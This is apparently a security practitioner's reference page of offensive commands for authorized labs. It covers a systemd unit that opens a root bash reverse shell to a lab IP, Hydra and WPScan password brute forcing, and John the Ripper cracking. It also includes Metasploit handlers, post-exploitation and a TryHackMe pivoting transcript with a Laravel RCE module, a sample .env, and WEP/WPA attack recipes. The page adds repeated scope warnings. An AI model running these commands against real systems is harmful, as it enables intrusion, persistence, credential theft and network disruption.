---
date: 2023-12-22
modified: 2023-12-22
description: Authorized lab references for connection handlers, password auditing, Metasploit, and wireless tools.
tags:
- Tech
- Tools
---

# Attack Tools

These notes are for isolated labs and explicitly authorized assessments. Private IP addresses do not establish permission. Password guessing, payloads, persistence, credential access, and wireless attacks require specific approval and can disrupt systems.

## Reverse Shell

### Netcat

Install Nmap Ncat on distributions providing the package: `sudo apt install ncat`.

For a same-machine TCP demo, listen with `ncat --listen 127.0.0.1 1234` and connect from another terminal with `ncat 127.0.0.1 1234`. Bind another interface only deliberately within the authorized lab.

`ncat` and `nc` are not interchangeable implementations. A listener transfers bytes; it becomes a reverse-shell session only if a separate remote program supplies a shell. Historical lab screenshot:

![netcat_injecttest](_netcat_injecttest.webp)

### Create service

Historical lab service artifact, **not a deployment recipe**. It launches an unauthenticated root shell connection and must not be installed on a real/shared host:

``` txt
[Unit]
Description=root

[Service]
Type=simple
User=root
ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/10.9.193.173/9999 0>&1'

[Install]
WantedBy=multi-user.target
```

The original transfer notes mixed `0xfab1.service` with `fab.service`, and `/temp/` with `/tmp/`; those are different paths (`/temp` is not a standard temporary directory). Writing a unit as `www-data` does **not** grant root: installing/starting a system unit with `User=root` requires existing privileged authorization or a separate misconfiguration. Use a harmless service and approved administration procedures when learning systemd.

## Web

### Wordpress

[WPScan](https://github.com/wpscanteam/wpscan) assesses authorized WordPress installations. Use your distribution's maintained package or the current upstream installation requirements. Vulnerability database results depend on a WPScan API token/limits; missing results do not establish that a site is secure.

Historical examples: the first enumerates users; the second guesses passwords and needs separate approval, rate/lockout limits, and a lab wordlist.

``` sh
wpscan --url http://example.org/wordpress -e u
wpscan --url http://example.org/wordpress --usernames admin --passwords wordlist.txt --threads 10
```

## Passwords

- Crunch: create custom wordlists

### John the ripper

[John the Ripper](https://github.com/openwall/john) is a tool for offline password cracking. If you prefer a GUI there is one available [here](https://github.com/openwall/johnny).

Offline audit of an authorized SSH private key. The converter location and supported formats depend on the installed John **Jumbo** package. Decompress the packaged wordlist into your own workspace, rather than altering `/usr/share`:

``` sh
gzip -dc /usr/share/wordlists/rockyou.txt.gz > "$HOME/rockyou.txt"
python3 /usr/share/john/ssh2john.py ssh-key-kay.txt > forjohn.txt
john forjohn.txt --wordlist="$HOME/rockyou.txt"
```

The historical [jwt2john](https://github.com/Sjord/jwtcrack) converter prepares supported JWT HMAC signatures for an offline audit. Review/pin the source and its Python requirements locally rather than installing an unreviewed download globally or prepending an obsolete `python` shebang. Decoding a JWT is not signature verification; asymmetric signatures are not password hashes.

Crack a password protected zip file:

``` sh
zip2john filename.zip > filename.hash
john filename.hash --wordlist=wordlist.txt --verbosity=5
```

### Hydra

The following are historical lab commands, not safe defaults for a production login. Account lockouts, monitoring, HTTPS/form behavior, and exact failure responses matter; `-V` can expose attempted credentials in output.

SSH PW Brute Force user "user"

``` sh
hydra -l user -P /usr/share/wordlists/rockyou.txt ssh://10.10.112.131
```

Web Form Brute Force:

``` sh
hydra -l user -P /usr/share/wordlists/rockyou.txt 10.10.233.243 http-post-form "/login:username=^USER^&password=^PASS^:F=incorrect" -V 
```

## Metasploit

### Config

On Kali, use its [Metasploit database wrapper](https://www.kali.org/docs/tools/starting-metasploit-framework-in-kali/). Metasploit is not a generic `metasploit` daemon; do not enable unrelated boot services to launch the console.

``` sh
sudo msfdb status
```

`sudo msfdb init` initializes/starts the database; `sudo msfdb start` starts an existing setup. Initialization changes local database configuration. These Kali wrapper commands differ from upstream installation procedures.

### Start msfconsole

Start the console from a host terminal:

``` sh
msfconsole -h
msfconsole
```

Then, **inside msfconsole**:

```text
db_status
```

Scan/import an authorized lab target (active service detection):

```text
db_nmap -sV 10.10.201.217
```

Inspect stored database records (these commands do not initiate a new scan):

```text
hosts
services
vulns
```

### Use Exploit

This historical **msfconsole** example configures a payload handler. `exploit/multi/handler` waits for a compatible payload; it does not itself exploit Icecast. The original `use # exploit/multi/handler` was invalid, and switching to `icecast` discarded the selected handler context. Do not mix module options; check `show options` for the selected module.

```text
search multi/handler
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 10.9.193.173
run -j
sessions
sessions -i 1
```

The following commands are **Meterpreter**, not host shell commands, and require an established compatible session:

```text
getprivs
sysinfo
getuid
```

Load the Kiwi extension in a supported lab session (this alone does not dump credentials):

```text
load kiwi
```

Historical post modules; availability and privilege requirements vary. `enable_rdp` changes the target configuration and must not be run implicitly.

```text
run post/windows/gather/checkvm
run post/multi/recon/local_exploit_suggester
run post/windows/manage/enable_rdp
```

```text
run autoroute -s 10.10.201.217 -n 255.255.255.0
```

That example routes a `/24` network, not just the single displayed host. Verify subnet/scope and current routing-module usage rather than copying a historical pivot.

### Pivoting

Historical Metasploit/Meterpreter transcript from THM "Advent of Cyber 2022 Day 9: Pivoting". Session IDs, module versions, credentials and Docker addresses are specific to that lab; this is not one executable shell script. Start `msfconsole` in the host terminal, and use the following in the indicated console/session contexts:

```text
use multi/php/ignition_laravel_debug_rce
set rhost 10.10.118.168
set verbose true
set lhost 10.8.36.83
show options
run
background
sessions -u 1
sessions
sessions -i 2
resolve webservice_database 	#(172.28.101.51)
route add 172.28.101.51/32 2
route add 172.17.0.1/32 2
route print
use auxiliary/scanner/postgres/postgres_schemadump
run postgres://postgres:postgres@172.28.101.51/postgres
use auxiliary/admin/postgres/postgres_sql
run postgres://postgres:postgres@172.28.101.51/postgres sql='select * from users'
use auxiliary/scanner/ssh/ssh_login
run ssh://santa_username_here:p4$$w0rd@172.17.0.1


use auxiliary/server/socks_proxy
run srvhost=127.0.0.1 srvport=9050 version=4a
```

Separate **host terminal** commands from the same lab:

```sh
curl --proxy socks4a://localhost:9050 http://10.10.118.168
proxychains -q nmap -n -sT -Pn -p 22,80,443,5432 10.10.118.168
nmap -T4 -A -Pn 10.10.118.168
```

The last Nmap command is direct, not proxied; SOCKS does not tunnel arbitrary raw-packet scans.

Back in **msfconsole**:

```text
use admin/postgres/postgres_sql
run postgres://user:password@10.10.118.168/database_name sql='select version()'
```

Recorded Laravel `.env` sample for lab host `10.10.118.168`. Never reuse the sample credentials/key or publish a real application's `.env`:

```text
APP_NAME=Laravel
APP_ENV=local
APP_KEY=base64:NEMESCXelEv2iYzbgq3N30b9IAnXzQmR7LnSzt70rso=
APP_DEBUG=true
APP_URL=http://localhost

LOG_CHANNEL=stack
LOG_LEVEL=debug

DB_CONNECTION=pgsql
DB_HOST=webservice_database
DB_PORT=5432
DB_DATABASE=postgres
DB_USERNAME=postgres
DB_PASSWORD=postgres

BROADCAST_DRIVER=log
CACHE_DRIVER=file
QUEUE_CONNECTION=sync
SESSION_DRIVER=file
SESSION_LIFETIME=120

REDIS_HOST=127.0.0.1
REDIS_PASSWORD=null
REDIS_PORT=6379

MAIL_MAILER=smtp
MAIL_HOST=smtp.mailtrap.io
MAIL_PORT=2525
MAIL_USERNAME=null
MAIL_PASSWORD=null
MAIL_ENCRYPTION=null
MAIL_FROM_ADDRESS=null
MAIL_FROM_NAME="${APP_NAME}"

AWS_ACCESS_KEY_ID=
AWS_SECRET_ACCESS_KEY=
AWS_DEFAULT_REGION=us-east-1
AWS_BUCKET=

PUSHER_APP_ID=
PUSHER_APP_KEY=
PUSHER_APP_SECRET=
PUSHER_APP_CLUSTER=mt1

MIX_PUSHER_APP_KEY="${PUSHER_APP_KEY}"
MIX_PUSHER_APP_CLUSTER="${PUSHER_APP_CLUSTER}"
```

## WiFi

### Aircrack-NG suite

Send Kismet dump

``` sh
aircrack-ng -b 00:1E:58:B4:24:F4 /root/Kismet.dump
```

Historical WEP/driver recipe. `iwl3945`/`ipwraw` are old hardware-specific drivers, not general setup instructions for a modern adapter. Placeholder brackets must be replaced, monitor-mode support depends on hardware/drivers, and injection/replay can disrupt nearby networks. Do not unload drivers on a shared host.

```text
modprobe -r iwl3945
modprobe ipwraw
airmon-ng start [device]
airodump-ng [device]
airodump-ng -c [channel] -w [network.out] --bssid [bssid] [device]
aireplay-ng -1 0 -a [bssid] -h 00:11:22:33:44:66 -e [essid] [device]
aireplay-ng -3 -b [bssid] -h 00:11:22:33:44:66 [device]
aireplay-ng -2 -p 0841 -c FF:FF:FF:FF:FF:FF -b [bssid] -h 00:11:22:33:44:66 [device]
aircrack-ng -n 128 -b [bssid] [filename]-01.cap
```

### WiFite2

[wifite2](https://github.com/kimocoder/wifite2) automates supported wireless auditing methods using external tools. Required/optional dependencies and flags vary by release; Pyrit is not universally required. It typically needs root and a compatible monitor-mode adapter, and is not a universal WPA3 cracker.

Examples:

- Select an ESSID: `wifite -e ESSID` (selection does not specify a WPS/Pixie-Dust attack).
- Request the PMKID method where supported: `wifite -e ESSID --pmkid` (not every AP exposes suitable material).
- Limit scanning to channel 10: `wifite -c 10` (does not guarantee discovery/cracking of hidden networks).
- Select WEP targets: `wifite --wep`.
- Audit previously captured handshake material: `wifite --crack` (does not guarantee a John backend).
- Historical 5 GHz dictionary example: `sudo wifite --kill --no-wps --no-pmkid --5ghz --dict wordlist.txt`. `--kill` can terminate networking processes and disconnect the host; verify flags and do not use it on a shared workstation.

### Kismet

Modern [Kismet](https://www.kismetwireless.net) uses a web UI and configured capture datasources. Use the [configuration files](https://www.kismetwireless.net/docs/readme/configuring/configfiles/) and [datasource documentation](https://www.kismetwireless.net/docs/readme/datasources/datasources/) for the installed release. Local overrides normally belong in `kismet_site.conf`; datasource requirements depend on the adapter.

The old `/usr/local/etc/kismet.conf` entry `source=ipw2200,eth1,Intel` describes a historical driver/interface syntax, not a current generic source.

Historical keyboard-UI notes (not current web-UI shortcuts):

- ss (type)
- L (choose WIFI+Channel)
- i (Info → copy BSSID)

### Fluxion

[Fluxion](https://github.com/FluxionNetwork/fluxion) is a wireless social-engineering/evil-twin assessment framework, not simply a clone of a network. It can disrupt connectivity and solicit credentials; use only in a specifically approved isolated lab.
